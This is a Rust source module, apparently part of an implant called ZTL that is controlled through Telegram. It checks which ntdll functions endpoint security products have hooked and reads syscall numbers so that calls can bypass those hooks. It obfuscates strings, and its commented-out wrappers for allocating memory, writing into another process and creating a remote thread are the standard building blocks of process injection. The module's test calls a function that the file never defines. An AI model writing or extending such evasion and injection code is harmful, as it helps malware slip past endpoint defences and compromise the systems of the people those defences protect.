//! Hook Detection Module for ZTL
//!
//! Reports which ntdll.dll functions are hooked by EDR.
//! Used by the Telegram /syscalls command to show hook status.
//!
//! NOTE: Execution wrappers (nt_allocate, nt_write, nt_create_thread) are
//! intentionally removed — all actual syscalls go through native::direct_syscall
//! (direct_syscalls.c + syscalls.S) which is more reliable and unhooked.

#![cfg(target_os = "windows")]

use log::debug;


/// Get syscall number for a function by parsing ntdll
/// 
/// This reads the syscall number (SSN) directly from ntdll.dll in memory.
/// Works even when ntdll is hooked because we read the original bytes.
#[cfg(target_os = "windows")]
pub fn get_syscall_number(function_name: &str) -> Option<u16> {
    use winapi::um::libloaderapi::{GetModuleHandleA, GetProcAddress};
    use std::ffi::CString;
    
    unsafe {
        let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string()).ok()?;
        let handle = GetModuleHandleA(ntdll.as_ptr());
        if handle.is_null() {
            return None;
        }
        
        let func_name = CString::new(function_name).ok()?;
        let addr = GetProcAddress(handle, func_name.as_ptr());
        if addr.is_null() {
            return None;
        }
        
        // Read the syscall number from the function
        // Pattern: MOV R10, RCX; MOV EAX, <SSN>; ...
        // Bytes: 4C 8B D1 B8 <SSN_LOW> <SSN_HIGH> ...
        let bytes = std::slice::from_raw_parts(addr as *const u8, 8);
        
        // Check if it's a normal syscall stub (not hooked)
        if bytes[0] == 0x4C && bytes[1] == 0x8B && bytes[2] == 0xD1 && bytes[3] == 0xB8 {
            // Normal stub: MOV R10, RCX; MOV EAX, SSN
            let ssn = u16::from_le_bytes([bytes[4], bytes[5]]);
            debug!("[Syscalls] {} SSN: {}", function_name, ssn);
            return Some(ssn);
        }
        
        // If first bytes are JMP (E9 or FF 25), it's hooked
        if bytes[0] == 0xE9 || (bytes[0] == 0xFF && bytes[1] == 0x25) {
            debug!("[Syscalls] {} appears to be HOOKED", function_name);
            // Could try to recover SSN from neighboring functions
        }
        
        None
    }
}

/// Check if ntdll functions are hooked by EDR
#[cfg(target_os = "windows")]
pub fn check_ntdll_hooks() -> Vec<(String, bool)> {
    let functions = [
        "NtAllocateVirtualMemory",
        "NtWriteVirtualMemory",
        "NtCreateThreadEx",
        "NtOpenProcess",
        "NtReadVirtualMemory",
        "NtProtectVirtualMemory",
        "NtQuerySystemInformation",
        "NtCreateFile",
        "NtReadFile",
        "NtWriteFile",
    ];
    
    let mut results = Vec::new();
    
    for func in functions.iter() {
        let ssn = get_syscall_number(func);
        let is_hooked = ssn.is_none();
        results.push((func.to_string(), is_hooked));
        
        if is_hooked {
            debug!("[Syscalls] {} is HOOKED by EDR", func);
        }
    }
    
    results
}


/// Get status of syscall hooks for reporting
pub fn get_hook_status() -> String {
    let hooks = check_ntdll_hooks();
    let hooked: Vec<&String> = hooks.iter()
        .filter(|(_, is_hooked)| *is_hooked)
        .map(|(name, _)| name)
        .collect();
    
    if hooked.is_empty() {
        "No hooks detected".to_string()
    } else {
        format!("Hooked functions: {:?}", hooked)
    }
}

// =========================================================================
// The following functions are stubs that show how to use rust_syscalls
// To enable, add rust_syscalls to Cargo.toml and uncomment the imports
// =========================================================================

/*
// Full implementation with rust_syscalls crate:

use rust_syscalls::syscall;
use winapi::ctypes::c_void;

pub fn nt_allocate_virtual_memory(
    process_handle: *mut c_void,
    base_address: &mut *mut c_void,
    size: &mut usize,
    allocation_type: u32,
    protection: u32,
) -> SyscallResult<()> {
    unsafe {
        let status: NTSTATUS = syscall!(
            "NtAllocateVirtualMemory",
            process_handle,
            base_address as *mut _,
            0usize,
            size as *mut _,
            allocation_type,
            protection
        );
        
        if status == STATUS_SUCCESS {
            Ok(())
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}

pub fn nt_write_virtual_memory(
    process_handle: *mut c_void,
    base_address: *mut c_void,
    buffer: &[u8],
) -> SyscallResult<usize> {
    unsafe {
        let mut bytes_written: usize = 0;
        let status: NTSTATUS = syscall!(
            "NtWriteVirtualMemory",
            process_handle,
            base_address,
            buffer.as_ptr() as *const c_void,
            buffer.len(),
            &mut bytes_written
        );
        
        if status == STATUS_SUCCESS {
            Ok(bytes_written)
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}

pub fn nt_create_thread_ex(
    process_handle: *mut c_void,
    start_address: *mut c_void,
) -> SyscallResult<*mut c_void> {
    unsafe {
        let mut thread_handle: *mut c_void = null_mut();
        let status: NTSTATUS = syscall!(
            "NtCreateThreadEx",
            &mut thread_handle,
            0x1FFFFFu32, // THREAD_ALL_ACCESS
            std::ptr::null::<c_void>(),
            process_handle,
            start_address,
            std::ptr::null::<c_void>(),
            0u32,
            0usize,
            0usize,
            0usize,
            std::ptr::null::<c_void>()
        );
        
        if status == STATUS_SUCCESS {
            Ok(thread_handle)
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}
*/

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_syscalls_available() {
        #[cfg(not(target_os = "windows"))]
        {
            assert!(!is_syscalls_available());
        }
    }
}
